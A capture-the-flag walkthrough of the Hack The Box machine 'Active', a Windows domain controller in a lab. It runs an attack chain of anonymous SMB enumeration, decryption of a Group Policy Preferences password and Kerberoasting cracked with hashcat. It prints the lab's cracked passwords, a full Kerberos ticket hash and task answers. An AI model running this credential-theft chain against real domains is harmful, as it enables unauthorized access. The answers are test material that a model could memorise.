# Active

[Machine link](https://app.hackthebox.com/machines/Active)

![Machine Badge](https://img.shields.io/badge/Machine-Active-brown)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-yellow)

| Property         | Value                                                                                                                               |
| ---------------- | ----------------------------------------------------------------------------------------------------------------------------------- |
| **OS**           | Windows                                                                                                                             |
| **Difficulty**   | Easy                                                                                                                                |
| **Release Date** | 2018-07-28                                                                                                                          |
| **Retire Date**  | 2024-05-04                                                                                                                          |
| **IP**           | `10.129.8.146`                                                                                                                      |
| **Techniques**   | SMB anonymous enumeration (`smbclient` / `smbmap`), GPP `Groups.xml` `cpassword` decryption (`gpp-decrypt`), Kerberoasting (`GetUserSPNs.py` / `hashcat`) |
| **Tags**         | `#windows` `#activedirectory` `#smb` `#gpp` `#kerberoasting`                                                                        |

---

## Summary

**Active** is an easy Windows machine featuring two classic Active Directory misconfigurations. Anonymous SMB access to the `Replication` share exposes a Group Policy Preferences `Groups.xml` file containing an AES-encrypted `cpassword` for `SVC_TGS`. Decrypting it with `gpp-decrypt` grants authenticated SMB access to read `user.txt`, and Kerberoasting the `Administrator` SPN (`active/CIFS:445`) via `GetUserSPNs.py` yields a TGS hash that cracks offline with `hashcat` to reveal the `Administrator` password.

---

## Enumeration

### Nmap Scan

```console
nmap -sC -sV 10.129.8.146                                                                                                                                                                  _ _
_ nmap -sC -sV 10.129.8.146
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-28 23:07 +0100
Nmap scan report for 10.129.8.146
Host is up (0.65s latency).
Not shown: 982 closed tcp ports (reset)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
| dns-nsid:
|_  bind.version: Microsoft DNS 6.1.7601 (1DB15D39)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-28 22:07:50Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49158/tcp open  msrpc         Microsoft Windows RPC
49165/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows
```

### Task 1

**How many SMB shares are shared by the target?**

```console
echo "10.129.8.146 active.htb" | sudo tee -a /etc/hosts

smbclient -N -L //10.129.8.146
Anonymous login successful

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        Replication     Disk
        SYSVOL          Disk      Logon server share
        Users           Disk
```

**ans:** `7`

### Task 2

**What is the name of the share that allows anonymous read access?**

```console
smbmap -H 10.129.8.146

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap
[+] IP: 10.129.8.146:445        Name: 10.129.8.146              Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        IPC$                                                    NO ACCESS       Remote IPC
        NETLOGON                                                NO ACCESS       Logon server share
        Replication                                             READ ONLY
        SYSVOL                                                  NO ACCESS       Logon server share
        Users                                                   NO ACCESS
```

**ans:** `Replication`

### Task 3

**Which file has encrypted account credentials in it?**

```console
❯ smbclient \\\\10.129.8.146\\Replication
Password for [WORKGROUP\dreamer]:
Anonymous login successful
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Sat Jul 21 11:37:44 2018
  ..                                  D        0  Sat Jul 21 11:37:44 2018
  active.htb                          D        0  Sat Jul 21 11:37:44 2018

                5217023 blocks of size 4096. 277562 blocks available
smb: \> cd active.htb\
smb: \active.htb\> ls
  .                                   D        0  Sat Jul 21 11:37:44 2018
  ..                                  D        0  Sat Jul 21 11:37:44 2018
  DfsrPrivate                       DHS        0  Sat Jul 21 11:37:44 2018
  Policies                            D        0  Sat Jul 21 11:37:44 2018
  scripts                             D        0  Wed Jul 18 19:48:57 2018

                5217023 blocks of size 4096. 278889 blocks available
smb: \active.htb\> cd Policies\
smb: \active.htb\Policies\> ls
  .                                   D        0  Sat Jul 21 11:37:44 2018
  ..                                  D        0  Sat Jul 21 11:37:44 2018
  {31B2F340-016D-11D2-945F-00C04FB984F9}      D        0  Sat Jul 21 11:37:44 2018
  {6AC1786C-016F-11D2-945F-00C04fB984F9}      D        0  Sat Jul 21 11:37:44 2018

                5217023 blocks of size 4096. 278889 blocks available
smb: \active.htb\Policies\> cd {31B2F340-016D-11D2-945F-00C04FB984F9}\
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\> ls
  .                                   D        0  Sat Jul 21 11:37:44 2018
  ..                                  D        0  Sat Jul 21 11:37:44 2018
  GPT.INI                             A       23  Wed Jul 18 21:46:06 2018
  Group Policy                        D        0  Sat Jul 21 11:37:44 2018
  MACHINE                             D        0  Sat Jul 21 11:37:44 2018
  USER                                D        0  Wed Jul 18 19:49:12 2018

                5217023 blocks of size 4096. 278889 blocks available
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\> cd USER\
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\USER\> ls
  .                                   D        0  Wed Jul 18 19:49:12 2018
  ..                                  D        0  Wed Jul 18 19:49:12 2018

                5217023 blocks of size 4096. 278889 blocks available
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\USER\> cd ..
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\> cd MACHINE\
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\> ls
  .                                   D        0  Sat Jul 21 11:37:44 2018
  ..                                  D        0  Sat Jul 21 11:37:44 2018
  Microsoft                           D        0  Sat Jul 21 11:37:44 2018
  Preferences                         D        0  Sat Jul 21 11:37:44 2018
  Registry.pol                        A     2788  Wed Jul 18 19:53:45 2018

                5217023 blocks of size 4096. 278889 blocks available
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\> cd Preferences\
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\> ls
  .                                   D        0  Sat Jul 21 11:37:44 2018
  ..                                  D        0  Sat Jul 21 11:37:44 2018
  Groups                              D        0  Sat Jul 21 11:37:44 2018

                5217023 blocks of size 4096. 278889 blocks available
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\> cd Groups\
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\> ls
  .                                   D        0  Sat Jul 21 11:37:44 2018
  ..                                  D        0  Sat Jul 21 11:37:44 2018
  Groups.xml                          A      533  Wed Jul 18 21:46:06 2018

                5217023 blocks of size 4096. 278889 blocks available
smb: \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\> get Groups.xml
getting file \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\Groups.xml of size 533 as Groups.xml (0.9 KiloBytes/sec) (average 0.9 KiloBytes/sec)
```

```bash
❯ cat Groups.xml
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}"><User clsid="{DF5F1855-51E5-4d24-8B1A-D9BDE98BA1D1}" name="active.htb\SVC_TGS" image="2" changed="2018-07-18 20:46:06" uid="{EF57DA28-5F69-4530-A59E-AAB58578219D}"><Properties action="U" newName="" fullName="" description="" cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ" changeLogon="0" noChange="1" neverExpires="1" acctDisabled="0" userName="active.htb\SVC_TGS"/></User>
</Groups>
```

**ans:** `Groups.xml`

### Task 4

**What is the decrypted password for the SVC_TGS account?**

Download `https://github.com/t0thkr1s/gpp-decrypt`, a Python script to decrypt the `cpassword` in `Groups.xml`:

```console
❯ git clone https://github.com/t0thkr1s/gpp-decrypt.git
Cloning into 'gpp-decrypt'...
remote: Enumerating objects: 114, done.
remote: Counting objects: 100% (114/114), done.
remote: Compressing objects: 100% (78/78), done.
remote: Total 114 (delta 45), reused 82 (delta 24), pack-reused 0 (from 0)
Receiving objects: 100% (114/114), 41.77 KiB | 274.00 KiB/s, done.
Resolving deltas: 100% (45/45), done.
❯ cd gpp-decrypt
❯ ls
CHANGELOG.md  gpp-decrypt.py  LICENSE         README.md  src
Dockerfile    groups.xml      pyproject.toml  setup.py
❯ python3 -m venv myenv
❯ source myenv/bin/activate
❯ pip install gpp-decrypt
Collecting gpp-decrypt
  Downloading gpp_decrypt-2.0.0-py3-none-any.whl.metadata (5.6 kB)
Collecting pycryptodome>=3.15.0 (from gpp-decrypt)
  Downloading pycryptodome-4.8.1-cp39-abi3-manylinux2014_x86_64.manylinux_2_17_x86_64.whl.metadata (5.4 kB)
Collecting colorama>=0.4.4 (from gpp-decrypt)
  Downloading colorama-0.4.6-py2.py3-none-any.whl.metadata (17 kB)
Downloading gpp_decrypt-2.0.0-py3-none-any.whl (19 kB)
Downloading colorama-0.4.6-py2.py3-none-any.whl (25 kB)
Downloading pycryptodome-4.8.1-cp39-abi3-manylinux2014_x86_64.manylinux_2_17_x86_64.whl (3.6 MB)
   ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 3.6/3.6 MB 986.1 kB/s  0:00:04
Installing collected packages: pycryptodome, colorama, gpp-decrypt
Successfully installed colorama-0.4.6 gpp-decrypt-2.0.0 pycryptodome-4.8.1
❯ python3 gpp-decrypt.py -f ~/Downloads/Groups.xml

                               __                                __
  ___ _   ___    ___  ____ ___/ / ___  ____  ____  __ __   ___  / /_
 / _ `/  / _ \  / _ \/___// _  / / -_)/ __/ / __/ / // /  / _ \/ __/
 \_, /  / .__/ / .__/     \_,_/  \__/ \__/ /_/    \_, /  / .__/\__/
/___/  /_/    /_/                                /___/  /_/

[ * ] Username: active.htb\SVC_TGS
[ * ] Password: GPPstillStandingStrong2k18
```

**ans:** `GPPstillStandingStrong2k18`

### Task 5: User Flag

```bash
❯ nxc smb active.htb -u svc_tgs -p 'GPPstillStandingStrong2k18' --shares
...
[*] Copying default configuration file
SMB         10.129.8.146    445    DC               [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:DC) (domain:active.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.8.146    445    DC               [+] active.htb\svc_tgs:GPPstillStandingStrong2k18
SMB         10.129.8.146    445    DC               [*] Enumerated shares
SMB         10.129.8.146    445    DC               Share           Permissions     Remark
SMB         10.129.8.146    445    DC               -----           -----------     ------
SMB         10.129.8.146    445    DC               ADMIN$                          Remote Admin
SMB         10.129.8.146    445    DC               C$                              Default share
SMB         10.129.8.146    445    DC               IPC$                            Remote IPC
SMB         10.129.8.146    445    DC               NETLOGON        READ            Logon server share
SMB         10.129.8.146    445    DC               Replication     READ
SMB         10.129.8.146    445    DC               SYSVOL          READ            Logon server share
SMB         10.129.8.146    445    DC               Users           READ
```

```console
❯ smbclient //active.htb/Users -U 'active.htb/svc_tgs'
Password for [ACTIVE.HTB\svc_tgs]:
Try "help" to get a list of possible commands.
smb: \> pwd
Current directory is \\active.htb\Users\
smb: \> ls
  .                                  DR        0  Sat Jul 21 15:39:20 2018
  ..                                 DR        0  Sat Jul 21 15:39:20 2018
  Administrator                       D        0  Mon Jul 16 11:14:21 2018
  All Users                       DHSrn        0  Tue Jul 14 06:06:44 2009
  Default                           DHR        0  Tue Jul 14 07:38:21 2009
  Default User                    DHSrn        0  Tue Jul 14 06:06:44 2009
  desktop.ini                       AHS      174  Tue Jul 14 05:57:55 2009
  Public                             DR        0  Tue Jul 14 05:57:55 2009
  SVC_TGS                             D        0  Sat Jul 21 16:16:32 2018
smb: \> cd SVC_TGS\
smb: \SVC_TGS\> ls
  .                                   D        0  Sat Jul 21 16:16:32 2018
  ..                                  D        0  Sat Jul 21 16:16:32 2018
  Contacts                            D        0  Sat Jul 21 16:14:11 2018
  Desktop                             D        0  Sat Jul 21 16:14:42 2018
  Downloads                           D        0  Sat Jul 21 16:14:23 2018
  Favorites                           D        0  Sat Jul 21 16:14:44 2018
  Links                               D        0  Sat Jul 21 16:14:57 2018
  My Documents                        D        0  Sat Jul 21 16:15:03 2018
  My Music                            D        0  Sat Jul 21 16:15:32 2018
  My Pictures                         D        0  Sat Jul 21 16:15:43 2018
  My Videos                           D        0  Sat Jul 21 16:15:53 2018
  Saved Games                         D        0  Sat Jul 21 16:16:12 2018
  Searches                            D        0  Sat Jul 21 16:16:24 2018

                5217023 blocks of size 4096. 278873 blocks available
smb: \SVC_TGS\> cd Desktop
smb: \SVC_TGS\Desktop\> ls
  .                                   D        0  Sat Jul 21 16:14:42 2018
  ..                                  D        0  Sat Jul 21 16:14:42 2018
  user.txt                           AR       34  Mon Dec 28 23:06:33 2026

                5217023 blocks of size 4096. 278873 blocks available
smb: \SVC_TGS\Desktop\> get user.txt
getting file \SVC_TGS\Desktop\user.txt of size 34 as user.txt (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)
smb: \SVC_TGS\Desktop\> exit
```

```bash
❯ cat user.txt
9cbc…7169
```

### Task 6

**Which service account on Active is vulnerable to Kerberoasting?**

```bash
❯ GetUserSPNs.py active.htb/svc_tgs
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Password:
ServicePrincipalName  Name           MemberOf                                                  PasswordLastSet             LastLogon                   Delegation
--------------------  -------------  --------------------------------------------------------  --------------------------  --------------------------  ----------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,CN=Users,DC=active,DC=htb  2018-07-18 20:06:40.351723  2026-12-28 23:06:35.293375
```

**ans:** `Administrator`

### Task 7

**What is the plaintext password for the administrator account?**

```bash
❯ GetUserSPNs.py active.htb/svc_tgs -request -outputfile administrator.hash
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Password:
ServicePrincipalName  Name           MemberOf                                                  PasswordLastSet             LastLogon                   Delegation
--------------------  -------------  --------------------------------------------------------  --------------------------  --------------------------  ----------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,CN=Users,DC=active,DC=htb  2018-07-18 20:06:40.351723  2026-12-28 23:06:35.293375



[-] CCache file is not found. Skipping...
❯ cat administrator.hash
$krb5tgs$23$*Administrator$ACTIVE.HTB$active.htb/Administrator*$cad6053bba803ac859b0b81505e2580f$752af4fa6896f0493f9b94846f68b6487191b494f0168f23cc08d3e2393389691cb955bb1a6d7e9153b6c17b25550cded94de6fd80a806298246f7f261acb05e06574441b57ce83715dc6cf834effc71650a170eb0204d4de2509428756b479beeb2fc911ba05e4a4c978819e226b26b0e95e4837357329fa8092212e0a2345b3923d60db53bc08cb96411b2a967f418b24d1fec50aa7a31bc04ddf00a176f35db243a07d8e4396964b20e54f369ac37423e4d774a6a590f26c88ce39f464c8f6ed2d5cfa19f173f5aa61f1bf26788ea1c928de67346d9f627060395e3a56f6b122d4bab9f48484683bfe293a980e93fa46c733b7f4945d150f5262243b6e71400e1bc3ba5540afb3451ca6c0512abc4270f07626ef5569661d6d386c73dc0b67e43307d6ad461214b3fa7db44d222945088d57123920b6617ad82cc50bd9c943230d30b9cba2656eedbcd61d0f6670d45f075c45b10f4ffcc51f4a6389bed50270ebc1c7ad3bc1290341e265bc598158b55ae2008f057badf71fce522a590b395428d431ad5d65a030ba08947faacf76763a0eea12972ee9452f4afc15c05c0aee903daaf255ddb518c2ef2eda418abefb267cdf768ed40c8b1644212072155bca2fc283b473b5fe5ff09f78ba196e256c25c56891d945c4421be4acd4c983c8ff5323d300cfdebc7d74700ecb169dbde4231395134053c37c087cfc744c667b0e7d8d62b4bb525d74d0ce24366c4a2ff44f7390c7e988a6e408d5ef94a7d2006a4c0296bc31e11886e333e50fd0baee4cdefab018c345c3c7938b2352f3bf4caac74776b35668316b5cef4867b38cbeefd5b355091814f77556e254f3c56c126ee0e03cede63e385869e2b37d047a305c04ff6f8cbdfa6ecd8d537566041c65a1f7e9fc3f1fd699a48f504a19e4d6bf2ac9baedaedc93f6acc670f281e6f642468f33bd555c41cf50c7aacdb28c83e58151a6099798170408ecb2c9988db9faf2422741050529e0cb1d0575d2c5e3a5c4cac60366827a9fa40d4a41ddf908165818cca9091a34f13928a8442d7e882c63e26aa2b8febd62afdcb0335bb3432cb27a5e1167043616ff4ed462e42a7a95a1d563c83772f7259f0393fdb6872f2049ded4c01754f0160a56edfe22f6d43dab9becb3709c6766bb9d6a264b8f2a4219134fd9bb787d15c7a07a0452ead109c4333b2c91c4a14301254cf4f9905c040a7a415e382a3486c94e55f86f8d2937d3db96b83e7e36de9d1
```

We run hashcat on it
Get the hash mode `hashcat --example-hashes | less` and run `/krb5tgs`

```bash
Hash mode #13100
  Name................: Kerberos 5, etype 23, TGS-REP
  Category............: Network Protocol
  Slow.Hash...........: No
  Deprecated..........: No
  Deprecated.Notice...: N/A
  Password.Type.......: plain
  Password.Len.Min....: 0
  Password.Len.Max....: 256
  Salt.Type...........: Embedded
  Salt.Len.Min........: 0
  Salt.Len.Max........: 256
  Kernel.Type(s)......: pure, optimized
  Example.Hash.Format.: plain
  Example.Hash........: $krb5tgs$23$*user$realm$test/spn*$b548e10f5694a...24d9a [Truncated, use --mach for full length]
  Example.Pass........: hashcat
  Benchmark.Mask......: ?a?a?a?a?a?a?a
  Autodetect.Enabled..: Yes
  Self.Test.Enabled...: Yes
  Potfile.Enabled.....: Yes
  Keep.Guessing.......: No
  Custom.Plugin.......: No
  Plaintext.Encoding..: ASCII, HEX
```

```bash
hashcat -m 13100 -a 0 administrator.hash /usr/share/wordlists/rockyou.txt

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

...:Ticketmaster1968
```

**ans:** `Ticketmaster1968`

### Root Flag

Using the cracked `Administrator` credentials, connect to the `Users` SMB share and retrieve `root.txt`:

```bash
❯ smbclient //active.htb/Users -U 'active.htb/Administrator'
Password for [ACTIVE.HTB\Administrator]:
Try "help" to get a list of possible commands.
smb: \> pwd
Current directory is \\active.htb\Users\
smb: \> dir
  .                                  DR        0  Sat Jul 21 15:39:20 2018
  ..                                 DR        0  Sat Jul 21 15:39:20 2018
  Administrator                       D        0  Mon Jul 16 11:14:21 2018
  All Users                       DHSrn        0  Tue Jul 14 06:06:44 2009
  Default                           DHR        0  Tue Jul 14 07:38:21 2009
  Default User                    DHSrn        0  Tue Jul 14 06:06:44 2009
  desktop.ini                       AHS      174  Tue Jul 14 05:57:55 2009
  Public                             DR        0  Tue Jul 14 05:57:55 2009
  SVC_TGS                             D        0  Sat Jul 21 16:16:32 2018

                5217023 blocks of size 4096. 278873 blocks available
smb: \> cd Administrator\
smb: \Administrator\> ls
  .                                   D        0  Mon Jul 16 11:14:21 2018
  ..                                  D        0  Mon Jul 16 11:14:21 2018
  AppData                           DHn        0  Mon Dec 28 23:05:59 2026
  Application Data                DHSrn        0  Mon Jul 16 11:14:15 2018
  Contacts                           DR        0  Mon Jul 30 14:50:10 2018
  Cookies                         DHSrn        0  Mon Jul 16 11:14:15 2018
  Desktop                            DR        0  Thu Jan 21 17:49:47 2021
  Documents                          DR        0  Mon Jul 30 14:50:10 2018
  Downloads                          DR        0  Thu Jan 21 17:52:32 2021
  Favorites                          DR        0  Mon Jul 30 14:50:10 2018
  Links                              DR        0  Mon Jul 30 14:50:10 2018
  Local Settings                  DHSrn        0  Mon Jul 16 11:14:15 2018
  Music                              DR        0  Mon Jul 30 14:50:10 2018
  My Documents                    DHSrn        0  Mon Jul 16 11:14:15 2018
  NetHood                         DHSrn        0  Mon Jul 16 11:14:15 2018
  NTUSER.DAT                       AHSn   524288  Mon Dec 28 23:06:35 2026
  ntuser.dat.LOG1                   AHS   262144  Mon Dec 28 23:41:38 2026
  ntuser.dat.LOG2                   AHS        0  Mon Jul 16 11:14:09 2018
  NTUSER.DAT{016888bd-6c6f-11de-8d1d-001e0bcde3ec}.TM.blf    AHS    65536  Mon Jul 16 11:14:15 2018
  NTUSER.DAT{016888bd-6c6f-11de-8d1d-001e0bcde3ec}.TMContainer00000000000000000001.regtrans-ms    AHS   524288  Mon Jul 16 11:14:15 2018
  NTUSER.DAT{016888bd-6c6f-11de-8d1d-001e0bcde3ec}.TMContainer00000000000000000002.regtrans-ms    AHS   524288  Mon Jul 16 11:14:15 2018
  ntuser.ini                         HS       20  Mon Jul 16 11:14:15 2018
  Pictures                           DR        0  Mon Jul 30 14:50:10 2018
...
smb: \Administrator\> cd Desktop\
smb: \Administrator\Desktop\> ls
  .                                  DR        0  Thu Jan 21 17:49:47 2021
  ..                                 DR        0  Thu Jan 21 17:49:47 2021
  desktop.ini                       AHS      282  Mon Jul 30 14:50:10 2018
  root.txt                           AR       34  Mon Dec 28 23:06:33 2026

                5217023 blocks of size 4096. 278873 blocks available
smb: \Administrator\Desktop\> get root.txt
getting file \Administrator\Desktop\root.txt of size 34 as root.txt (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)
smb: \Administrator\Desktop\> exit
❯ cat root.txt
eec0…2580
```
